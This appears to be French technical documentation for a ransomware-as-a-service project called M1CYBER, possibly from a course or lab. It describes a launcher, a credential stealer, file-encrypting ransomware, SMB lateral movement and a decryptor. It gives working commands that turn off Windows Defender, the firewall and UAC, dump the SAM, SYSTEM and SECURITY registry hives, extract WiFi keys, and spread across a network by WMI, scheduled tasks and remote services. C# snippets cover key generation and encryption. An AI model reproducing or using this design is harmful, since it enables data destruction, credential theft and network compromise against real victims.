# Documentation Technique — M1CYBER RaaS

## Table des matières

1. [Vue d'ensemble](#vue-densemble)
2. [Launcher.cs](#launchercs)
3. [Ransomware.cs](#ransomwarecs)
4. [CredentialStealer.cs](#credentialstealercs)
5. [SMBPropagation.cs](#smbpropagationcs)
6. [Decryptor.cs](#decryptorcs)
7. [Schéma de chiffrement](#schéma-de-chiffrement)
8. [Artefacts](#artefacts)

---

## Vue d'ensemble

```
Launcher.exe (orchestrateur)
│
├── [Phase 1] CredentialStealer.exe
│   ├── SAM / SYSTEM / SECURITY hives
│   ├── Chrome / Edge SQLite → URLs + usernames
│   ├── netsh wlan → WiFi SSID + passwords
│   └── cmdkey /list → saved credentials
│
├── [Phase 2] Ransomware.exe
│   ├── RNGCryptoServiceProvider → AES-256 key (32 bytes)
│   ├── Recursive file scan (depth ≤ 10)
│   ├── AES-256-CBC encryption per file
│   ├── SystemParametersInfo + Registry + TranscodedWallpaper
│   └── Multi-path LISEZ_MOI.txt
│
└── [Phase 3] SMBPropagation.exe
    ├── ARP + net view + ping sweep discovery
    ├── TCP port 445 parallel scan
    └── 6 lateral movement vectors
```

---

## Launcher.cs

### Rôle

Point d'entrée qui orchestre les 3 phases. Loggue tout dans `C:\Windows\Temp\raas_launcher.log`.

### Points d'entrée

```csharp
static void Main(string[] args)
{
    LogClear();
    Log("M1CYBER RaaS Launcher v2 - Starting attack sequence");
    Log($"Running as: {Environment.UserDomainName}\\{Environment.UserName}");

    DisableDefender();
    RunPhase("CredentialStealer.exe");
    RunPhase("Ransomware.exe");
    RunPhase("SMBPropagation.exe");
}
```

### Exécution des sous-processus

```csharp
static bool RunPhase(string exeName)
{
    // Cherche l'exe dans 5 dossiers :
    // AppDomain.BaseDirectory, C:\M1CYBER, C:\Windows\Temp\_M1CYBER_staging,
    // C:\Windows\Temp, C:\Users\Public

    ProcessStartInfo psi = new ProcessStartInfo
    {
        FileName = exePath,
        UseShellExecute = true,
        CreateNoWindow = true,  // Compatible session 0 (WMI remote)
    };
    p.WaitForExit(120000);      // Timeout 2 min par phase
}
```

### Désactivation des défenses

```csharp
powershell Set-MpPreference -DisableRealtimeMonitoring $true
powershell Set-MpPreference -DisableBehaviorMonitoring $true
powershell Set-MpPreference -DisableIOAVProtection $true
netsh advfirewall set allprofiles state off
reg add HKLM\...\EnableLUA /d 0 /f     // UAC
```

---

## Ransomware.cs

### Algorithme de chiffrement

```
AES-256-CBC avec PKCS#7 padding

Format du fichier chiffré :
┌────────────────┬─────────────────────────────┐
│ IV (16 octets) │ Ciphertext (multiple de 16) │
└────────────────┴─────────────────────────────┘

Extension ajoutée : .M1CYBER
```

### Génération de clé

```csharp
static byte[] GenerateKey()
{
    using (var rng = new RNGCryptoServiceProvider())
    {
        byte[] key = new byte[32];  // 256 bits
        rng.GetBytes(key);
        return key;
    }
}
// Stockée en Base64 dans C:\Windows\Temp\_key_M1CYBER.dat
```

### Périmètre de scan

Le ransomware scanne récursivement (profondeur max 10) :

| Source | Dossiers |
|--------|----------|
| `SpecialFolder.Desktop` | Bureau |
| `SpecialFolder.MyDocuments` | Documents |
| `%USERPROFILE%\Downloads` | Téléchargements |
| `%USERPROFILE%\Pictures` | Images |
| `%USERPROFILE%\Videos` | Vidéos |
| `%USERPROFILE%\Music` | Musique |
| `SpecialFolder.ApplicationData` | AppData\Roaming |
| `SpecialFolder.LocalApplicationData` | AppData\Local |
| `%USERPROFILE%\OneDrive` | OneDrive |
| `DriveInfo.GetDrives()` | Tous les disques (sauf C:) |
| `Network DriveInfo` | Lecteurs réseau mappés |
| `net view` + `net view \\server` | Partages réseau découverts |

### Exclusions système

```csharp
C:\Windows\System32, C:\Windows\SysWOW64, C:\Windows\Boot,
C:\Windows\WinSxS, C:\Program Files, C:\Program Files (x86),
C:\$Recycle.Bin, C:\System Volume Information, C:\Recovery
```

Filtrage par `StartsWith` (préfixe exact) pour éviter les faux positifs.

### Wallpaper

3 méthodes en cascade :

```csharp
1. SystemParametersInfo(0x0014, ...)     // API Win32 directe
2. reg add HKCU\Control Panel\Desktop    // Registre utilisateur
   + RUNDLL32 UpdatePerUserSystemParameters
3. TranscodedWallpaper                   // Copie dans chaque profil
   C:\Users\*\AppData\Roaming\...\TranscodedWallpaper
```

### Note de rançon

Écrite dans tous les emplacements possibles :
- `%USERPROFILE%\Desktop\LISEZ_MOI.txt`
- `C:\Users\Public\Desktop\LISEZ_MOI.txt`
- `C:\Users\Public\Documents\LISEZ_MOI.txt`
- `C:\Users\{chaque profil}\Desktop\LISEZ_MOI.txt`
- `C:\Users\{chaque profil}\Documents\LISEZ_MOI.txt`

### Découverte des partages réseau

```csharp
static List<string> DiscoverNetworkShares()
{
    net view                     // Liste les serveurs SMB visibles
    net view \\server            // Liste les partages par serveur
    net share                    // Fallback : partages locaux
}
```

---

## CredentialStealer.cs

### Sources de credentials

| Source | Méthode | Artefact |
|--------|---------|----------|
| **SAM** | `reg save HKLM\SAM` | `sam.hiv` |
| **SYSTEM** | `reg save HKLM\SYSTEM` | `system.hiv` |
| **SECURITY** | `reg save HKLM\SECURITY` | `security.hiv` |
| **Chrome** | SQLite `Login Data` → extraction | Rapport JSON |
| **Edge** | SQLite `Login Data` → extraction | Rapport JSON |
| **WiFi** | `netsh wlan show profile key=clear` | Rapport JSON |
| **cmdkey** | `cmdkey /list` | Rapport JSON |
| **Contexte** | `whoami /priv`, `net user`, `ipconfig /all` | Rapport JSON |

### Note DPAPI

Les mots de passe Chrome/Edge sont chiffrés via **DPAPI** Windows. Le rapport inclut URLs/usernames avec une note indiquant d'utiliser **Mimikatz** pour le déchiffrement.

### Format de sortie

```
C:\Windows\Temp\_stolen_creds_M1CYBER\
├── sam.hiv
├── system.hiv
├── security.hiv
├── chrome_logins_tmp.db      (copie SQLite)
├── edge_logins_tmp.db         (copie SQLite)
└── credentials_report.json    (rapport consolidé)
```

---

## SMBPropagation.cs

### Architecture de propagation

```
PropagateToTarget(targetIp)
│
├── [1] TryWMIExec        ← Copie via C$ + wmic process call create
├── [2] TrySchTasksExec    ← Copie via C$ + schtasks /ru SYSTEM
├── [3] TryMountAndCopy    ← net use C$ + copy + WMI/SchTasks
├── [4] TryWritableShare   ← Enum shares → test write → remote exec
├── [5] TryRemoteService   ← sc \\IP create/start
└── [6] TryLogonScriptInject ← NETLOGON/SYSVOL write test
```

### Méthodes d'exécution distante

```csharp
static void TryRemoteExec(targetIp, launcherPath)
{
    TrySchTasksNoPassword()     // NT AUTHORITY\NETWORK SERVICE
    TryPowerShellRemoting()     // Invoke-Command / Invoke-WmiMethod
    TrySchTasksAsUser()         // DOMAIN\user (nécessite /rp)
    TryStartupFolder()          // Dépôt dans le dossier Démarrage
    TryAtCommand()              // at.exe (déprécié)
    TryWMIWithCredentials()     // WMI PSCredential::Empty
}
```

### Découverte réseau

```csharp
ARP cache (arp -a)           → Hôtes déjà contactés
net view                     → Serveurs SMB visibles
Ping sweep 1-254             → Scan actif du sous-réseau
TCP connect port 445         → Confirmation SMB
```

### Partage accessible en écriture

```csharp
TryWritableShare()
    → net view \\IP           → énumération des partages
    → Test write              → création/suppression fichier test
    → Copie des 5 payloads    → si écriture OK
    → TryRemoteExec()         → tentative d'exécution
```

---

## Decryptor.cs

### Processus de déchiffrement

```csharp
1. Charger la clé Base64 → byte[32]
2. Scanner tous les profils pour *.M1CYBER
3. Pour chaque fichier :
   a. Lire IV (16 premiers octets)
   b. Lire ciphertext (reste)
   c. AES-256-CBC Decrypt (PKCS7)
   d. Écrire plaintext (nom original)
   e. Supprimer .M1CYBER
4. Restaurer fond d'écran
5. Supprimer LISEZ_MOI.txt
6. Détruire clé + logs
```

---

## Schéma de chiffrement

```
┌──────────┐    ┌───────────┐    ┌──────────────┐    ┌──────────┐
│ Plaintext│───▶│ Générer   │───▶│ AES-256-CBC  │───▶│ Écrire   │
│ (fichier)│    │ IV (16 B) │    │ Encryptor    │    │ IV+Cipher │
└──────────┘    └───────────┘    └──────────────┘    └─────┬────┘
     │                                                      │
     └──── Supprimer l'original ─────────────────────────────┘
                          │
                    ┌─────▼──────┐
                    │  .M1CYBER  │
                    └────────────┘
```

---

## Artefacts

| Fichier | Emplacement | Durée de vie |
|---------|-------------|-------------|
| `_key_M1CYBER.dat` | `C:\Windows\Temp\` | Jusqu'au déchiffrement |
| `_log_M1CYBER.json` | `C:\Windows\Temp\` | Jusqu'au déchiffrement |
| `ransom_wallpaper.bmp` | `C:\Windows\Temp\` | Jusqu'au déchiffrement |
| `LISEZ_MOI.txt` | Multi-emplacements | Jusqu'au déchiffrement |
| `raas_launcher.log` | `C:\Windows\Temp\` | Persistant (debug) |
| `raas_smb_propagation.log` | `C:\Windows\Temp\` | Persistant (debug) |
| `_stolen_creds_M1CYBER\` | `C:\Windows\Temp\` | Jusqu'à suppression manuelle |
